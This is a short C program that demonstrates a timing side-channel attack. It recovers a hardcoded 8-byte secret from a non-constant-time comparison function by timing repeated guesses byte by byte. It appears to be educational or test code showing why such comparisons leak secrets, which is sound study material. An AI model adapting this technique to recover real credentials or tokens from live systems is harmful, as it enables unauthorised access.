/* Byte-at-a-time timing recovery demonstration against naive_compare */
#include "compare.h"
#include <stdio.h>
#include <string.h>
#include <time.h>

static const uint8_t TARGET_SECRET[8] = "TIMING42";

int main(void) {
    uint8_t guess[8] = {0};
    for (size_t pos = 0; pos < 8; pos++) {
        uint64_t best_ns = 0;
        uint8_t best_byte = 0;
        for (int cand = 32; cand < 127; cand++) {
            guess[pos] = (uint8_t)cand;
            struct timespec t0, t1;
            clock_gettime(CLOCK_MONOTONIC_RAW, &t0);
            for (int r = 0; r < 50000; r++) {
                if (naive_compare(TARGET_SECRET, 8, guess, 8)) {
                    best_byte = (uint8_t)cand;
                    goto exact_match;
                }
            }
            clock_gettime(CLOCK_MONOTONIC_RAW, &t1);
            uint64_t dt = (uint64_t)(t1.tv_sec - t0.tv_sec) * 1000000000ull + (uint64_t)(t1.tv_nsec - t0.tv_nsec);
            if (dt > best_ns) {
                best_ns = dt;
                best_byte = (uint8_t)cand;
            }
        }
exact_match:
        guess[pos] = best_byte;
    }
    printf("Recovered: %.8s\n", (const char *)guess);
    return 0;
}
